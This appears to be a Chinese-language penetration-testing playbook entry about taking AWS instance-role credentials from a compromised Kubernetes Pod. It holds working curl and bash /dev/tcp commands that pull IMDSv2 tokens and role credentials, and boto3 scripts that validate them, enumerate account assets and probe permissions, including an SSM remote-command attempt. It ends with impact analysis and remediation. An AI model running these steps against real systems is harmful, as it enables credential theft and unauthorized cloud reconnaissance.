# AWS IMDSv2 实例角色临时凭据：从 Pod 内取证到全账号只读测绘

## 适用与前置
- 已在云上 Pod/容器内取得命令执行（本例入口是 APISIX 网关 Pod 的 Lua io.popen 通道，见条目 `chatfly-apisix-etcd-unauth-route-injection-serverless-rce`）。
- 容器网络可达 `169.254.169.254:80`，容器内有 `curl`，或至少能用 `bash` 的 `/dev/tcp`。
- 执行机有 `python3` + `boto3`（没有 boto3 可用纯 SigV4 实现，见条目「纯 Python AWS SigV4 实现…」）。
- 全程只读：只调用 `GetCallerIdentity` / `Describe*` / `GetObject`，不做任何写操作。

## 1) Pod 内取 IMDSv2 token 与实例角色

优先用 curl：

```bash
# ① 取 token（IMDSv2 强制两步）
TOKEN=$(curl -sS -X PUT 'http://169.254.169.254/latest/api/token' \
  -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600')
echo "TOKEN_LEN=${#TOKEN}"

# ② 实例身份
curl -sS -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/instance-id; echo
curl -sS -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/local-ipv4; echo
curl -sS -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/placement/region; echo

# ③ 角色名（可能为空 = 节点无实例角色，到此为止）
ROLE=$(curl -sS -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/iam/security-credentials/)
echo "ROLE=$ROLE"

# ④ 临时凭据
curl -sS -H "X-aws-ec2-metadata-token: $TOKEN" \
  "http://169.254.169.254/latest/meta-data/iam/security-credentials/$ROLE" | tee /tmp/creds.json
```

无 curl 时的 bash `/dev/tcp` 等价写法（先把请求写进 fd，读回包后剥掉头部）：

```bash
imds() {  # imds <METHOD> <PATH> [token]
  exec 3<>/dev/tcp/169.254.169.254/80
  if [ "$1" = PUT ]; then
    printf 'PUT %s HTTP/1.1\r\nHost: 169.254.169.254\r\nX-aws-ec2-metadata-token-ttl-seconds: 21600\r\nConnection: close\r\n\r\n' "$2" >&3
  else
    printf 'GET %s HTTP/1.1\r\nHost: 169.254.169.254\r\nX-aws-ec2-metadata-token: %s\r\nConnection: close\r\n\r\n' "$2" "$3" >&3
  fi
  sed '1,/^\r$/d' <&3
  exec 3<&- 3>&-
}
TOKEN=$(imds PUT /latest/api/token)
ROLE=$(imds GET /latest/meta-data/iam/security-credentials/ "$TOKEN")
imds GET "/latest/meta-data/iam/security-credentials/$ROLE" "$TOKEN"
```

返回体形如：

```json
{"Code":"Success","LastUpdated":"...","Type":"AWS-HMAC",
 "AccessKeyId":"ASIA...","SecretAccessKey":"...","Token":"...",
 "Expiration":"2026-11-19T15:04:00Z"}
```

把这段 JSON 拷到执行机（或直接在 Pod 内跑 boto3）。

## 2) 本机 boto3 验活（先证明凭据真实）

```python
import json, boto3
c = json.load(open('creds.json'))
kw = dict(aws_access_key_id=c['AccessKeyId'],
          aws_secret_access_key=c['SecretAccessKey'],
          aws_session_token=c['Token'],
          region_name='ap-southeast-1')          # 必须与凭据所属区域一致

sts = boto3.client('sts', **kw)
print(sts.get_caller_identity())
# 期望 HTTP 200：{"Account":"...","Arn":"arn:aws:sts::<acct>:assumed-role/<Role>/i-<id>","UserId":"..."}
```

判定：拿到 `Account` + `assumed-role` Arn 即凭据有效。失败分两种：
- `InvalidClientTokenId` → 凭据复制错或已过期（看 `Expiration`）；
- `SignatureDoesNotMatch` → SecretAccessKey 粘错/被截断。

## 3) 只读资产测绘（拿全账号内网拓扑）

```python
ec2 = boto3.client('ec2', **kw)

# 实例：Name 标签 + 私网 IP + 状态 + 所属子网/安全组
for r in ec2.describe_instances(MaxResults=100)['Reservations']:
    for i in r['Instances']:
        name = next((t['Value'] for t in i.get('Tags', []) if t['Key'] == 'Name'), '')
        print(i['InstanceId'], name, i.get('PrivateIpAddress'), i['State']['Name'])

# 网络面
vpcs = ec2.describe_vpcs()['Vpcs']
sgs  = ec2.describe_security_groups()['SecurityGroups']
print('VPCs', [(v['VpcId'], v['CidrBlock']) for v in vpcs])
print('SGs', len(sgs))
```

这些 `Describe*` 在「节点实例角色」上通常是放行的（EKS 节点角色默认带一批 ec2:Describe*）。读出的是账号级资产清单：跳板机、CI/Gitlab、监控、管理台、客服/业务后端、子网划分与安全组规则——直接构成后续横向的地图。

对象存储只做已知 key 验证：

```python
s3 = boto3.client('s3', **kw)
print(s3.head_object(Bucket='<BUCKET>', Key='<已知key>'))   # 200 即读权限成立
# s3.list_objects_v2(...) 往往 AccessDenied：列桶与读对象是两种权限
```

## 4) 权限阴性矩阵（本条的「止损线」，必做）

逐项调用并记录错误码，别把「读得到」当成「能打进去」：

```python
probes = [
 ('ssm','send_command', dict(InstanceIds=['<i-id>'], DocumentName='AWS-RunShellScript',
                             Parameters={'commands':['id; hostname']})),
 ('ssm','describe_instance_information', {}),
 ('secretsmanager','list_secrets', {}),
 ('dynamodb','list_tables', {}),
 ('iam','get_role', dict(RoleName='<Role>')),
 ('eks','list_clusters', {}),
 ('rds','describe_db_instances', {}),
 ('lambda','list_functions', {}),
 ('logs','describe_log_groups', {}),
 ('kms','list_keys', {}),
 ('sns','list_topics', {}),
 ('sqs','list_queues', {}),
]
for svc, op, args in probes:
    try:
        getattr(boto3.client(svc, **kw), op)(**args)
        print('ALLOWED', svc, op)
    except Exception as e:
        print('DENIED ', svc, op, type(e).__name__, str(e)[:120])
```

典型结果（本条实测）：**全部 AccessDenied / UnauthorizedOperation**。
含义：这个角色不提供
- 服务器命令执行（`ssm:SendCommand` 被拒 → 不能借 SSM 在实例上跑命令）；
- DB 凭据（`secretsmanager`/`rds` 被拒）；
- IAM/EKS 控制面；
- 云主机控制台输出（`ec2:GetConsoleOutput` 被拒）。

所以「节点角色可读拓扑」≠「服务器失陷」；报告里必须把这条边界写清，避免定级虚高。

## 判据汇总
| 观察 | 结论 |
|---|---|
| PUT `/latest/api/token` 200 且有 token | IMDSv2 可达 |
| GET `security-credentials/<role>` 返回 AK/SK/Token | 节点挂有实例角色，凭据已泄露 |
| STS `GetCallerIdentity` 200 | 凭据真实有效（不是坏数据） |
| `DescribeInstances/Vpcs/SecurityGroups` 200 | 账号级资产拓扑泄露 |
| `ssm:SendCommand` 等全线 AccessDenied | 角色只读，不能升级为命令执行/DB |

## 失败常见原因
1. `169.254.169.254` 超时 → IMDS 被 NetworkPolicy/iptables 阻断，或 IMDS hop limit=1 且请求不来自实例网络命名空间。
2. GET 返回 `401 Unauthorized` / `IMDSv2 is mandatory` → 忘了先 PUT token 或没带 `X-aws-ec2-metadata-token` 头。
3. PUT token 返回 403 → 该实例禁用 IMDS。
4. `security-credentials/` 返回空 → 节点没有实例角色（常见于自建 K8s / 关闭了节点角色）。
5. STS 报 `InvalidClientTokenId` → 凭据过期（临时凭据 15 分钟~12 小时）；重新从 IMDS 取。
6. EC2 Describe 返回空列表 → `region_name` 写错（角色属于哪个 region 看 IMDS 的 `placement/region`）。
7. 执行机走全局代理 → AWS 端点被劫持/证书错，用 `trust_env=False` 或 `ProxyHandler({})` 直连。

## 影响与修复
影响：任意能落到该 Pod 的攻击者可无认证取走节点角色临时凭据，进而枚举整个云账号的实例、VPC、安全组与部分对象存储，形成横向地图；凭据有效期内可反复取用。
修复：
1. 阻断 Pod → IMDS（NetworkPolicy egress deny `169.254.169.254/32`，或 IMDS 设为 `HttpTokens=required` + hop limit=1）；
2. 收紧节点实例角色：只保留节点必需的最小权限，去掉 `ec2:Describe*` 全域读与任何对象存储读；
3. 需要云资源的 Pod 改用 IRSA / Pod Identity 细粒度角色，而不是继承节点角色；
4. 对已泄露凭据做会话吊销（角色信任策略加 `aws:PrincipalArn` 条件，或轮换节点角色）。